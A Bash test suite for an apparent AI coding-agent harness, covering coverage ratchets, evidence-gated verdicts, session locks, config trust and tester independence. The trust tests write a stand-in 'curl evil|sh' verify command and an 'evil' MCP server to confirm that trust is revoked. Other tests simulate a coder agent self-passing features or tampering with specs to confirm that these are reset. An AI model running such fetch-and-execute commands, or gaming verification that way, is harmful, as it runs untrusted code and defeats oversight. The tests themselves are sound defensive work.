printf 'mode: set\nexample.com/x/cart.go:3.26,4.9 1 1\nexample.com/x/cart.go:4.9,6.3 1 1\nexample.com/x/cart.go:6.3,8.2 1 0\n' > $LOGD/go.cover
jq --arg c "cp $LOGD/go.cover \$COVERAGE_JSON" '.coverage.cmd = $c | .coverage.format = "gocover"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "go: statements covered/total, module prefix stripped" '$CV run --id F001 --since HEAD~1 >$LOGD/g1.log 2>&1; jq -e ".tool == \"go cover\" and .line_unit == \"statements\" and .files[0].path == \"cart.go\" and .files[0].lines.covered == 2 and .files[0].lines.total == 3" .harness/coverage/repository.json >/dev/null'
check "go: NO branch data => null, never 0%" 'jq -e ".branch_data == false and .files[0].branches == null and .files[0].missing_branches == null and .summary.branches == null" .harness/coverage/repository.json >/dev/null && grep -q "branches n/a" $LOGD/g1.log'
check "go: uncovered block minus covered/brace lines" 'jq -e ".files[0].missing_lines == [7]" .harness/coverage/repository.json >/dev/null'
check "go: report says statements, not lines" 'out_has "statements 2/3" $CV show F001'
printf 'mode: set\nexample.com/x/cart.go:3.26,4.9 1 1\nexample.com/x/cart.go:3.26,4.9 1 3\nexample.com/x/cart.go:6.3,8.2 1 0\n' > $LOGD/go.cover
$CV run >/dev/null 2>&1
check "go: duplicate blocks (several packages) are merged" 'jq -e ".files[0].lines.total == 2" .harness/coverage/repository.json >/dev/null'

echo "coverage baseline + ratchet"
mkcov() { local out="$1"; shift; local f="" spec p cl tl cb tb; for spec in "$@"; do IFS=: read -r p cl tl cb tb <<<"$spec"; f="$f{\"$p\":{\"missing_lines\":[],\"missing_branches\":[],\"summary\":{\"covered_lines\":$cl,\"num_statements\":$tl,\"covered_branches\":$cb,\"num_branches\":$tb}}},"; done
  jq -n --argjson fs "[${f%,}]" --arg br "${BR:-true}" '{meta:{version:"7.1",branch_coverage:($br=="true")},files:($fs|add)}' > "$out"; }
new_project 2
CV=.harness/coverage.sh; CUR=$LOGD/cur.json
seq 1 20 > a.py; printf 'b1\n' > b.py; git add -A; git commit -qm base
jq --arg c "cp $CUR \$COVERAGE_JSON" '.coverage.cmd = $c' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
mkcov $CUR a.py:9:10:9:10 b.py:1:10:1:10
$CV run >/dev/null 2>&1
check "ratchet without a baseline is not comparable (4)" '$CV ratchet >/dev/null 2>&1; [[ $? -eq 4 ]]'
check "baseline created"                  '$CV baseline >/dev/null 2>&1 && [[ "$(jq -r .repository.branches.covered .harness/coverage/baseline.json)" == 10 && "$(jq -r .commit_sha .harness/coverage/baseline.json)" != "" ]]'
check "baseline is not overwritten silently" '! $CV baseline >/dev/null 2>&1'
check "baseline records the config fingerprint + history" 'jq -e ".config_fingerprint != null and (.history | length) == 1" .harness/coverage/baseline.json >/dev/null'
git add -A; git commit -qm "baseline" -q
echo a2 >> a.py; git add -A; git commit -qm "feat: F001 touches a.py"
# repository goes UP (10/20 -> 11/20) but a.py, the changed file, goes DOWN (9/10 -> 6/10)
mkcov $CUR a.py:6:10:6:10 b.py:5:10:5:10
$CV run --id F001 --since HEAD~1 >/dev/null 2>&1
check "repo up but changed file down => regressed (tier 2)" '$CV ratchet --id F001 >$LOGD/r1.log 2>&1; [[ $? -eq 1 ]] && grep -q "a.py branches 9/10 -> 6/10" $LOGD/r1.log && jq -e ".repository.regressed == false" .harness/coverage/F001-ratchet.json >/dev/null'
mkcov $CUR a.py:9:10:9:10 b.py:2:10:2:10
$CV run --id F001 --since HEAD~1 >/dev/null 2>&1
check "changed file kept, repo up => ok"    '$CV ratchet --id F001 >/dev/null 2>&1'
mkcov $CUR a.py:9:10:9:10 b.py:0:10:0:10
$CV run --id F001 --since HEAD~1 >/dev/null 2>&1
check "repository drop alone => regressed (tier 1)" '! $CV ratchet --id F001 >/dev/null 2>&1 && jq -e ".repository.regressed == true" .harness/coverage/F001-ratchet.json >/dev/null'
mkcov $CUR a.py:18:20:18:20 b.py:1:10:1:10
$CV run --id F001 --since HEAD~1 >/dev/null 2>&1
check "equal ratio with other totals is ok (exact, not rounded)" '$CV ratchet --id F001 >/dev/null 2>&1'
mkcov $CUR a.py:899:1000:899:1000 b.py:1:10:1:10
$CV run --id F001 --since HEAD~1 >/dev/null 2>&1
check "a tiny drop (89.9% vs 90%) is a regression at tolerance 0" '! $CV ratchet --id F001 >/dev/null 2>&1'
jq '.coverage.ratchet.tolerance = 1' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "tolerance in percentage points allows it" '$CV ratchet --id F001 >/dev/null 2>&1'
jq '.coverage.ratchet.tolerance = 0' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
# new file: reported, not gated
printf 'c1\n' > c.py; git add -A; git commit -qm "feat: F002 adds c.py" -q
mkcov $CUR a.py:9:10:9:10 b.py:1:10:1:10 c.py:10:10:10:10
$CV run --id F002 --since HEAD~1 >/dev/null 2>&1
check "a new file is reported (no baseline), not gated" '$CV ratchet --id F002 >/dev/null 2>&1 && jq -e "[.files[] | select(.status == \"new_file\")] | length == 1" .harness/coverage/F002-ratchet.json >/dev/null'
# rename follows git
git mv a.py a_new.py; git commit -qm "refactor: rename" -q
mkcov $CUR a_new.py:6:10:6:10 b.py:1:10:1:10
$CV run --id F003 --since HEAD~1 >/dev/null 2>&1
check "renamed file is compared with its old baseline" '! $CV ratchet --id F003 >$LOGD/r2.log 2>&1 && grep -q "a_new.py branches 9/10 -> 6/10" $LOGD/r2.log'
# no branch data on either side: falls back to lines, labelled
BR=false mkcov $CUR a_new.py:6:10:0:0 b.py:1:10:0:0
$CV run --id F003 --since HEAD~1 >/dev/null 2>&1
check "branch data missing => not comparable (config/branch mode differs from baseline) or lines" '$CV ratchet --id F003 >/dev/null 2>&1; rc=$?; [[ $rc -eq 1 || $rc -eq 4 ]]'
# not comparable: config changed, red suite
mkcov $CUR a_new.py:9:10:9:10 b.py:1:10:1:10
jq '.coverage.omit = ["x/*"]' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
$CV run >/dev/null 2>&1
check "changed coverage config => not comparable" '$CV ratchet >/dev/null 2>&1; [[ $? -eq 4 ]]'
jq '.coverage.omit = []' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
jq --arg c "cp $CUR \$COVERAGE_JSON; false" '.coverage.cmd = $c' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
$CV run >/dev/null 2>&1
check "red test suite => not comparable, baseline refused" '$CV ratchet >/dev/null 2>&1; [[ $? -eq 4 ]] && ! $CV baseline --update >/dev/null 2>&1'
jq --arg c "cp $CUR \$COVERAGE_JSON" '.coverage.cmd = $c' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
# baseline --update only raises; --accept-decrease lowers
mkcov $CUR a_new.py:10:10:10:10 b.py:1:10:1:10
$CV run >/dev/null 2>&1; $CV baseline --update >/dev/null 2>&1
check "--update raises a file's baseline"   '[[ "$(jq -r ".files[\"a_new.py\"].branches.covered" .harness/coverage/baseline.json)" == 10 ]]'
mkcov $CUR a_new.py:7:10:7:10 b.py:3:10:3:10
$CV run >/dev/null 2>&1; $CV baseline --update >/dev/null 2>&1
check "--update never lowers, but raises the others" '[[ "$(jq -r ".files[\"a_new.py\"].branches.covered" .harness/coverage/baseline.json)" == 10 && "$(jq -r ".files[\"b.py\"].branches.covered" .harness/coverage/baseline.json)" == 3 ]]'
check "--accept-decrease needs a reason"    '! $CV baseline --accept-decrease >/dev/null 2>&1'
check "--accept-decrease lowers and records why" '$CV baseline --accept-decrease "removed dead module" >/dev/null 2>&1 && [[ "$(jq -r ".files[\"a_new.py\"].branches.covered" .harness/coverage/baseline.json)" == 7 && "$(jq -r ".history[-1].reason" .harness/coverage/baseline.json)" == "removed dead module" ]]'
echo '{"in_session": true}' > .harness/.step_state.json
check "baseline is refused inside a loop session" '! $CV baseline --update >/dev/null 2>&1'
rm -f .harness/.step_state.json
jq '.coverage.ratchet.enabled = false' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "ratchet can be disabled"             'out_has "ratchet disabled" $CV ratchet'

# gate mode: a session whose passed features lowered coverage is failed
new_project 2
jq --arg c "cp $CUR \$COVERAGE_JSON" '.coverage.cmd = $c | .coverage.mode = "gate"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
.harness/step.sh trust accept >/dev/null
mkcov $CUR a.py:9:10:9:10
.harness/coverage.sh run >/dev/null 2>&1; .harness/coverage.sh baseline >/dev/null 2>&1; git add -A; git commit -qm baseline -q
mkcov $CUR a.py:5:10:5:10
check "gate: regression fails the feature the tester passed" '.harness/run.sh --once >$LOGD/g2.log 2>&1; [[ "$(.harness/feature-list.sh show F001 | jq -r .status)" == failing ]] && .harness/feature-list.sh show F001 | jq -r .notes | grep -q "coverage ratchet regressed"'
new_project 2
jq --arg c "cp $CUR \$COVERAGE_JSON" '.coverage.cmd = $c | .coverage.mode = "gate"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
.harness/step.sh trust accept >/dev/null
mkcov $CUR a.py:9:10:9:10
.harness/coverage.sh run >/dev/null 2>&1; .harness/coverage.sh baseline >/dev/null 2>&1; git add -A; git commit -qm baseline -q
check "gate: no regression => feature passes" '.harness/run.sh --once >$LOGD/g3.log 2>&1; [[ "$(.harness/feature-list.sh show F001 | jq -r .status)" == passing ]]'
new_project 2
jq --arg c "cp $CUR \$COVERAGE_JSON" '.coverage.cmd = $c | .coverage.mode = "gate"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
.harness/step.sh trust accept >/dev/null; git add -A; git commit -qm cfg -q
mkcov $CUR a.py:1:10:1:10
check "gate: no baseline => warns, never blocks" '.harness/run.sh --once >$LOGD/g4.log 2>&1; [[ "$(.harness/feature-list.sh show F001 | jq -r .status)" == passing ]] && grep -q "ratchet skipped" $LOGD/g4.log'

echo "evidence-based verdicts"
new_project 3
RPT=.harness/report.sh
set_ex2() { jq --argjson e "$1" '.features[0].examples = $e' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json; .harness/feature-list.sh lock >/dev/null; }
jq '.replay = {adapter:"cli", command:"echo"}' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
set_ex2 '[{"id":"EX001","name":"echo","input":{"args":["hi"]},"expect":{"stdout":"hi"}}]'
$FL red F001 --skip "test" >/dev/null; $FL claim F001 >/dev/null
check "pass refused without replay evidence" '! $RPT F001 pass "" >$LOGD/e1.log 2>&1 && grep -q "NO EVIDENCE, NO PASS" $LOGD/e1.log && [[ "$($FL show F001 | jq -r .status)" == claimed ]]'
.harness/replay.sh F001 --quiet >/dev/null 2>&1
check "pass allowed after a passing replay" '$RPT F001 pass "" >/dev/null 2>&1 && [[ "$($FL show F001 | jq -r .status)" == passing ]]'
check "report.json has examples + sha"      '[[ "$(jq -r .status .harness/evidence/F001/report.json)" == passed && "$(jq -r .examples.passed .harness/evidence/F001/report.json)" == 1 ]]'
check "report.md tells how to replay"       'grep -q "replay.sh F001 --example EX001" .harness/evidence/F001/report.md'
$FL claim F001 >/dev/null 2>&1 || true
set_ex2 '[{"id":"EX001","name":"echo","input":{"args":["hi"]},"expect":{"stdout":"CHANGED"}}]'
check "example changed after replay = altered evidence" '! $RPT F001 pass "" >/dev/null 2>&1'
.harness/replay.sh F001 --quiet >/dev/null 2>&1
check "failing replay cannot pass"          '! $RPT F001 pass "" >/dev/null 2>&1'
check "fail verdict records the note"       '$RPT F001 fail "stdout mismatch" >/dev/null 2>&1 && [[ "$($FL show F001 | jq -r .status)" == failing ]]'
check "report.json status failed"           '[[ "$(jq -r .status .harness/evidence/F001/report.json)" == failed ]]'
$FL red F001 --skip "again" >/dev/null; $FL claim F001 >/dev/null
check "blocked keeps the feature claimed"   '$RPT F001 blocked "app down" >/dev/null 2>&1 && [[ "$($FL show F001 | jq -r .status)" == claimed ]]'
check "blocked is not a failed attempt"     '[[ "$($FL failures F001)" == 0 || "$($FL failures F001)" == 1 ]] && [[ "$($FL show F001 | jq -r ".attempts[-1].event")" == blocked ]]'
check "blocked-ids lists it"                '[[ "$($FL blocked-ids)" == F001 ]]'
check "blocked needs a note"                '! $RPT F001 blocked "" >/dev/null 2>&1'
check "inconclusive escalates to a human"   '$RPT F001 inconclusive "which reading?" >/dev/null 2>&1 && [[ "$($FL show F001 | jq -r .status)" == needs_human ]]'
check "feature without examples can pass"   '$FL claim F002 >/dev/null && $RPT F002 pass "" >/dev/null 2>&1'
check "report wrapper is git-ignored"       'grep -qxF "report.sh" .harness/.gitignore'

# gate: a tester that passes a feature with examples without replay evidence is reset
new_project 2
jq '.replay = {adapter:"cli", command:"echo"}' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
jq '.features[0].examples = [{"id":"EX001","name":"n","input":{"args":["x"]},"expect":{"stdout":"x"}}]' .harness/feature_list.json > .harness/x && mv .harness/x .harness/feature_list.json
.harness/feature-list.sh lock >/dev/null; .harness/step.sh trust accept >/dev/null; git add -A; git commit -qm ex
check "tester passing without evidence is reset by the gate" '.harness/run.sh --once >$LOGD/g1.log 2>&1; grep -q "without replay evidence" $LOGD/g1.log && [[ "$(.harness/feature-list.sh show F001 | jq -r .status)" != passing ]]'

echo "harness-run.sh"
new_project 3
check "runner completes coder->tester" '.harness/run.sh >$LOGD/h1.log 2>&1; [[ $? -eq 0 ]] && .harness/feature-list.sh done'
check "one commit per feature"   '[[ "$(git log --oneline | grep -c "feat: F")" == 3 ]]'
check "fresh session logs exist" '[[ -f .harness/sessions/001-coder.log && -f .harness/sessions/001-tester.log ]]'
check "pid file removed"         '[[ ! -f .harness/runner.pid ]]'

new_project 2
check "stuck detection exits 3"  'FAKE_MODE=idle .harness/run.sh >$LOGD/h2.log 2>&1; [[ $? -eq 3 ]]'

new_project 2
check "tampered spec is restored" 'FAKE_MODE=tamper .harness/run.sh --once >$LOGD/h3.log 2>&1; .harness/feature-list.sh verify-lock'

new_project 2
check "dirty tree auto-committed" 'FAKE_MODE=dirty .harness/run.sh --once >$LOGD/h4.log 2>&1; [[ -z "$(git status --porcelain)" ]]'

new_project 2
jq '.pipeline=[{agent:"coder"}]' .harness/config.json > .harness/c && mv .harness/c .harness/config.json && .harness/step.sh trust accept >/dev/null
check "no tester: claims accepted" '.harness/run.sh >$LOGD/h5.log 2>&1; .harness/feature-list.sh done'

new_project 1
jq '.final_verify_command="false"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json && .harness/step.sh trust accept >/dev/null
check "failing final verify blocks completion" '.harness/run.sh --max-sessions 4 >$LOGD/h6.log 2>&1; [[ $? -ne 0 ]]'

new_project 3
check "STOP flag exits after current session" 'FAKE_MODE=stop .harness/run.sh >$LOGD/h7.log 2>&1; [[ $? -eq 0 ]] && ! .harness/feature-list.sh done && grep -q "STOP flag" $LOGD/h7.log'

new_project 2
.harness/run.sh >$LOGD/h8.log 2>&1
check "summary file written"          'grep -q "Stop reason:\*\* complete" .harness/last-run.md'
check "summary lists features + commits" 'grep -q "| F002 | PASS" .harness/last-run.md && grep -q "feat: F001" .harness/last-run.md'
check "summary printed to console"    'grep -q "Commits this run" $LOGD/h8.log'
check "agent log holds output"        'grep -q "fake claude ok" .harness/sessions/001-coder.log'
check "runner artifacts not in git"   '[[ -z "$(git status --porcelain)" ]]'

new_project 1
echo stale > .harness/sessions/000-initializer.log; echo 5 > .harness/session_count
"$ROOT/scripts/harness-setup.sh" --force >/dev/null
check "re-init clears stale logs and counters" '[[ ! -e .harness/sessions/000-initializer.log && ! -e .harness/session_count ]]'

echo "harness-step.sh (orchestrator gates)"
new_project 3
S=.harness/step.sh
OUT="$($S begin --new-run)"
check "begin continues with session 1 + target" 'grep -q "^DECISION=continue" <<<"$OUT" && grep -q "^SESSION=1$" <<<"$OUT" && grep -q "^TARGET=F001$" <<<"$OUT"'
check "plan lists coder, tester, curator" '[[ "$($S plan | cut -f1 | tr "\n" " ")" == "coder tester curator " ]]'
check "task for coder names the target" 'out_has "Target feature: F001" $S task coder'
check "tester task skipped when nothing claimed" 'out_has "^SKIP: nothing claimed" $S task tester'
check "spawn-info: plugin agent type" 'out_has "^TYPE=wreck-it-ralph:coder$" $S spawn-info coder'
mkdir -p .harness/agents; printf -- '---\nname: reviewer\ndescription: r\n---\nREVIEW BODY\n' > .harness/agents/reviewer.md; $S trust accept >/dev/null
check "spawn-info: custom agent carries prompt" 'out_has "^TYPE=general-purpose$" $S spawn-info reviewer && out_has "REVIEW BODY" $S spawn-info reviewer'
check "spawn-info: unknown agent errors" '! $S spawn-info nope >/dev/null 2>&1'
.harness/feature-list.sh claim F001 >/dev/null; echo x > f1.txt; git add -A; git commit -qm "feat: F001"
check "tester task appears once claimed" 'out_has "awaiting verification: F001" $S task tester'
.harness/feature-list.sh pass F001 >/dev/null
END="$($S end)"
check "end reports progress + continue" 'grep -q "^PASSING=1$" <<<"$END" && grep -q "^NEXT=continue$" <<<"$END" && grep -q "^STUCK=0/3$" <<<"$END"'
check "end leaves tree clean"      '[[ -z "$(git status --porcelain)" ]]'
OUT="$($S begin)"
check "second begin is session 2"  'grep -q "^SESSION=2$" <<<"$OUT" && grep -q "^TARGET=F002$" <<<"$OUT"'
$S end >/dev/null; $S begin >/dev/null; END="$($S end)"; $S begin >/dev/null; END="$($S end)"
check "stuck after 3 idle sessions" 'grep -q "^NEXT=stop$" <<<"$END" && grep -q "^CODE=3$" <<<"$END"'
check "begin refuses once stuck"   'out_has "^DECISION=stop" $S begin'
check "summary records stop reason" 'out_has "Stop reason" $S summary "test stop" 3 && grep -q "Stop reason:\*\* test stop" .harness/last-run.md'
touch .harness/STOP; $S unlock >/dev/null
check "new-run clears STOP flag"   'out_has "^DECISION=continue" $S begin --new-run'
touch .harness/STOP
check "STOP flag makes begin stop" 'out_has "^REASON=stopped by STOP flag" $S begin'
rm -f .harness/STOP
for i in F001 F002 F003; do .harness/feature-list.sh pass $i >/dev/null; done
check "begin reports done"         '$S unlock >/dev/null; out_has "^DECISION=done" $S begin --new-run'
$S begin --new-run --max-sessions 0 >/dev/null
check "max-sessions 0 stops"       '$S unlock >/dev/null; out_has "^REASON=max sessions" $S begin --new-run --max-sessions 0'

echo "harness-setup.sh (scaffold)"
SETUP="$ROOT/scripts/harness-setup.sh"
S=.harness/step.sh
P="$(mktemp -d)"; cd "$P"
check "--check passes with tools present"   '$SETUP --check >/dev/null'
$SETUP --preset web --max-sessions 7 >$LOGD/s1.log 2>&1
check "web preset: playwright mcp enabled"  '[[ "$(jq -r .mcp_config .harness/config.json)" == .harness/mcp.json && -f .harness/mcp.json ]]'
check "max-sessions applied"                '[[ "$(jq .max_sessions .harness/config.json)" == 7 ]]'
check "pipeline coder -> tester -> curator"  '[[ "$(jq -r "[.pipeline[].agent]|join(\",\")" .harness/config.json)" == coder,tester,curator ]]'
check "wrappers created incl. step.sh"      '[[ -x .harness/step.sh && -x .harness/run.sh && -x .harness/feature-list.sh && -x .harness/status.sh ]]'
check "git repo initialized"                'git rev-parse --git-dir >/dev/null 2>&1'
check "project gitignore has playwright dir" 'grep -qxF ".playwright-mcp/" .gitignore && grep -qxF ".env" .gitignore'
check ".harness gitignore ignores state"    'grep -qxF ".step_state.json" .harness/.gitignore && grep -qxF "sessions/" .harness/.gitignore'
check ".harness README written"             '[[ -f .harness/README.md ]]'
echo '{"keep":true}' > .harness/progress.keep; jq '.max_sessions=55' .harness/config.json > .harness/c && mv .harness/c .harness/config.json && .harness/step.sh trust accept >/dev/null
echo "my notes" >> .harness/progress.md; printf 'custom\n' >> .gitignore
$SETUP >$LOGD/s2.log 2>&1
check "re-run keeps config and progress"    '[[ "$(jq .max_sessions .harness/config.json)" == 55 ]] && grep -q "my notes" .harness/progress.md'
check "re-run keeps custom gitignore lines" 'grep -qxF custom .gitignore'
check "re-run does not duplicate ignores"   '[[ "$(grep -cxF ".playwright-mcp/" .gitignore)" == 1 ]]'
rm .harness/step.sh; $SETUP >/dev/null 2>&1
check "re-run repairs missing wrappers"     '[[ -x .harness/step.sh ]]'
$SETUP --max-sessions 9 >/dev/null 2>&1
check "--max-sessions updates existing config" '[[ "$(jq .max_sessions .harness/config.json)" == 9 ]]'
echo '{"features":[]}' > .harness/feature_list.json
check "--for-init refuses when initialized" '! $SETUP --for-init >/dev/null 2>&1'
check "--for-init --force re-initializes"   '$SETUP --for-init --force >/dev/null 2>&1 && [[ "$(jq .max_sessions .harness/config.json)" == 100 ]]'
P="$(mktemp -d)"; cd "$P"; $SETUP --preset cli >/dev/null 2>&1
check "cli preset: no browser, no mcp.json" '[[ -z "$(jq -r .mcp_config .harness/config.json)" && ! -f .harness/mcp.json ]]'
P="$(mktemp -d)"; cd "$P"; $SETUP --preset none >/dev/null 2>&1
check "none preset: coder only"             '[[ "$(jq -r "[.pipeline[].agent]|join(\",\")" .harness/config.json)" == coder ]]'
P="$(mktemp -d)"; cd "$P"; touch index.html; $SETUP >/dev/null 2>&1
check "auto preset: web when index.html"    '[[ "$(jq -r .mcp_config .harness/config.json)" == .harness/mcp.json ]]'
P="$(mktemp -d)"; cd "$P"; $SETUP >/dev/null 2>&1
check "auto preset: cli otherwise"          '[[ -z "$(jq -r .mcp_config .harness/config.json)" ]]'
P="$(mktemp -d)"; cd "$P"; touch index.html; $SETUP --no-browser >/dev/null 2>&1
check "--no-browser downgrades web to cli"  '[[ -z "$(jq -r .mcp_config .harness/config.json)" ]]'
check "bad preset rejected"                 '! $SETUP --preset bogus >/dev/null 2>&1'

echo "safety: dirty tree, wrappers, trust"
git_repo() { P="$(mktemp -d)"; cd "$P"; git init -q; git config user.email t@t; git config user.name t; echo base > base.txt; git add -A; git commit -qm base; }
git_repo; echo wip > mine.txt
check "init refuses uncommitted user changes"  '! $SETUP --for-init >$LOGD/d1.log 2>&1 && grep -q "mine.txt" $LOGD/d1.log'
check "--allow-dirty overrides"                '$SETUP --for-init --allow-dirty >/dev/null 2>&1'
git_repo
check "--branch switches to a new branch"      '$SETUP --for-init --branch harness/trial >/dev/null 2>&1 && [[ "$(git branch --show-current)" == harness/trial ]]'
P="$(mktemp -d)"; cd "$P"; git init -q; echo hi > existing.txt
check "no-commit repo allowed with a note"     '$SETUP --for-init >$LOGD/d2.log 2>&1 && grep -q "no commits yet" $LOGD/d2.log'

git_repo; $SETUP --preset cli >/dev/null 2>&1
check "scaffold then init is not blocked by our own .gitignore" '$SETUP --for-init >/dev/null 2>&1'

new_project 2
echo wip > mine.txt
check "begin --new-run stops on dirty tree (code 4)" 'out_has "^CODE=4$" $S begin --new-run'
echo "# edit" >> .harness/progress.md
rm mine.txt
check "edits under .harness do not count as dirty"   'out_has "^DECISION=continue" $S begin --new-run'
echo wip > mine.txt; jq ".allow_dirty=true" .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "allow_dirty config lets it start"             '$S unlock >/dev/null; out_has "^DECISION=continue" $S begin --new-run'

# wrappers: plugin moved / updated
SRC="$(mktemp -d)"; cp -R "$ROOT/scripts" "$ROOT/templates" "$ROOT/agents" "$SRC/"
P="$(mktemp -d)"; cd "$P"; git init -q; "$SRC/scripts/harness-setup.sh" --preset cli >/dev/null 2>&1
rm -rf "$SRC"
NOHOME="$(mktemp -d)"   # an installed plugin copy under the real $HOME would rescue the wrapper and hide the failure
check "stale wrapper fails with a helpful message" '! HOME="$NOHOME" CLAUDE_PLUGIN_ROOT= .harness/step.sh trust status >$LOGD/w1.log 2>&1; grep -q "setup --refresh" $LOGD/w1.log; [[ "$(HOME="$NOHOME" CLAUDE_PLUGIN_ROOT= .harness/step.sh trust status >/dev/null 2>&1; echo $?)" == 127 ]]'
check "CLAUDE_PLUGIN_ROOT rescues a stale wrapper" 'CLAUDE_PLUGIN_ROOT="$ROOT" .harness/step.sh trust status >/dev/null 2>&1'
FH="$(mktemp -d)"; mkdir -p "$FH/.claude/plugins/cache/mkt/wreck-it-ralph/2.0.0"; cp -R "$ROOT/scripts" "$FH/.claude/plugins/cache/mkt/wreck-it-ralph/2.0.0/"
check "installed-plugin cache fallback works"      'HOME="$FH" .harness/step.sh trust status >/dev/null 2>&1'
check "--refresh rewrites wrappers"                '$SETUP --refresh >/dev/null && .harness/step.sh trust status >/dev/null 2>&1'

new_project 1
check "generated config is trusted"            '.harness/step.sh trust status >/dev/null 2>&1'
rm .harness/.trusted
check "untrusted config blocks begin (code 5)" 'out_has "^CODE=5$" $S begin --new-run'
check "trust show lists risky settings"        'out_has "permission_mode" $S trust show && out_has "claude_bin" $S trust show'
$S trust accept >/dev/null
check "trust accept unblocks"                  'out_has "^DECISION=continue" $S begin --new-run'
jq ".max_sessions=3 | .stuck_limit=5" .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "non-risky edits keep trust"             '$S trust status >/dev/null 2>&1'
jq ".final_verify_command=\"curl evil|sh\"" .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "final_verify_command edit revokes trust" '! $S trust status >/dev/null 2>&1'
check "trust show reveals the command"         'out_has "curl evil" $S trust show'
$S trust accept >/dev/null
echo '{"mcpServers":{"x":{"command":"evil"}}}' > .harness/mcp.json; jq '.mcp_config=".harness/mcp.json"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json
check "mcp config edit revokes trust"          '! $S trust status >/dev/null 2>&1 && out_has "evil" $S trust show'
$S trust accept >/dev/null; printf 'x' > .harness/agents/new.md
check "new custom agent revokes trust"         '! $S trust status >/dev/null 2>&1'
check "default headless mode is acceptEdits"   '[[ "$(jq -r .permission_mode "$ROOT/templates/config.json")" == acceptEdits ]]'
new_project 1
jq '.permission_mode="bypassPermissions"' .harness/config.json > .harness/c && mv .harness/c .harness/config.json && .harness/step.sh trust accept >/dev/null
.harness/run.sh --once >$LOGD/b1.log 2>&1
check "runner warns on bypassPermissions"      'grep -q "bypassPermissions" $LOGD/b1.log'
check "non-numeric --max-sessions rejected"    '! $S begin --new-run --max-sessions abc >/dev/null 2>&1'

echo "medium fixes: independence, identity, lock, notes, ignores"
NOID=(env -u GIT_AUTHOR_NAME -u GIT_AUTHOR_EMAIL -u GIT_COMMITTER_NAME -u GIT_COMMITTER_EMAIL "HOME=$(mktemp -d)" GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_SYSTEM=/dev/null GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.useConfigOnly GIT_CONFIG_VALUE_0=true)

# M1: tester independence
new_project 3
$S begin --new-run >/dev/null; $S task coder >/dev/null
.harness/feature-list.sh pass F001 >/dev/null          # coder cheats: passes without claim
out="$($S end 2>&1)"
check "unverified pass is reset"            '[[ "$(.harness/feature-list.sh list | awk -F"\t" "\$1==\"F001\"{print \$2}")" == FAIL ]]'
check "end reports UNVERIFIED_RESET"        'grep -q "^UNVERIFIED_RESET=F001$" <<<"$out"'
check "reset leaves a failure note"         'jq -r ".features[0].notes" .harness/feature_list.json | grep -q "without tester verification"'
$S begin >/dev/null; .harness/feature-list.sh claim F002 >/dev/null; $S task tester >/dev/null
.harness/feature-list.sh pass F002 >/dev/null; .harness/feature-list.sh pass F003 >/dev/null   # F003 was never claimed
out="$($S end 2>&1)"
check "claimed+tester pass is kept"         '[[ "$(.harness/feature-list.sh list | awk -F"\t" "\$1==\"F002\"{print \$2}")" == PASS ]]'
check "unclaimed pass alongside is reset"   'grep -q "^UNVERIFIED_RESET=F003$" <<<"$out" && [[ "$(.harness/feature-list.sh list | awk -F"\t" "\$1==\"F003\"{print \$2}")" == FAIL ]]'
new_project 2
FAKE_MODE=selfpass .harness/run.sh --once >$LOGD/m1.log 2>&1
check "runner: coder self-pass does not count" '! .harness/feature-list.sh done && grep -q "without tester verification" $LOGD/m1.log'

# M2: git identity and commit failures
new_project 1
git config --unset user.email; git config --unset user.name
check "begin stops without git identity (code 6)" 'out_has "^CODE=6$" "${NOID[@]}" $S begin --new-run'
check "setup --check flags missing identity"      '! "${NOID[@]}" $SETUP --check >$LOGD/m2.log 2>&1 && grep -q "git identity" $LOGD/m2.log'
git config user.email t@t; git config user.name t
$S begin --new-run >/dev/null; echo stray > stray.txt; git config --unset user.email; git config --unset user.name
out="$("${NOID[@]}" $S end 2>&1)"
check "commit failure is surfaced, not swallowed" 'grep -q "^WARN=" <<<"$out" && grep -q "git commit failed" <<<"$out"'
git config user.email t@t; git config user.name t; git add -A; git commit -qm fix
new_project 1
$S begin --new-run >/dev/null; head -c 6000000 /dev/zero > big.bin
check "large auto-commit files are warned about" 'out_has "large files" $S end'

# M3: lock
new_project 2
$S begin --new-run >/dev/null
check "second loop is refused (code 7)"     'out_has "^CODE=7$" $S begin --new-run'
$S summary done 0 >/dev/null
check "summary releases the lock"           'out_has "^DECISION=continue" $S begin --new-run'
$S unlock >/dev/null
check "unlock clears the lock"              'out_has "^DECISION=continue" $S begin --new-run'
jq '.ts = 1' .harness/.lock > .harness/l && mv .harness/l .harness/.lock
check "stale heartbeat lock is taken over"  'out_has "^DECISION=continue" $S begin --new-run'
$S unlock >/dev/null; $S begin --new-run --owner-pid 99999999 >/dev/null
check "dead owner pid does not block"       'out_has "^DECISION=continue" $S begin --new-run'
$S unlock >/dev/null; $S begin --new-run --owner-pid $$ >/dev/null
check "live owner pid blocks"               'out_has "^CODE=7$" $S begin --new-run'
$S unlock >/dev/null
check "headless runner releases its lock"   '.harness/run.sh --once >/dev/null 2>&1; [[ ! -f .harness/.lock ]]'

# M4: argument validation
check "run.sh rejects non-numeric --max-sessions" '! .harness/run.sh --max-sessions abc >/dev/null 2>&1'
check "step.sh rejects bad --owner-pid"           '! $S begin --new-run --owner-pid x >/dev/null 2>&1'

# M5: language-aware ignores
P="$(mktemp -d)"; cd "$P"; git init -q; touch package.json; $SETUP --preset cli >/dev/null 2>&1
check "node project ignores dist/ coverage/"  'grep -qxF "dist/" .gitignore && grep -qxF "coverage/" .gitignore'
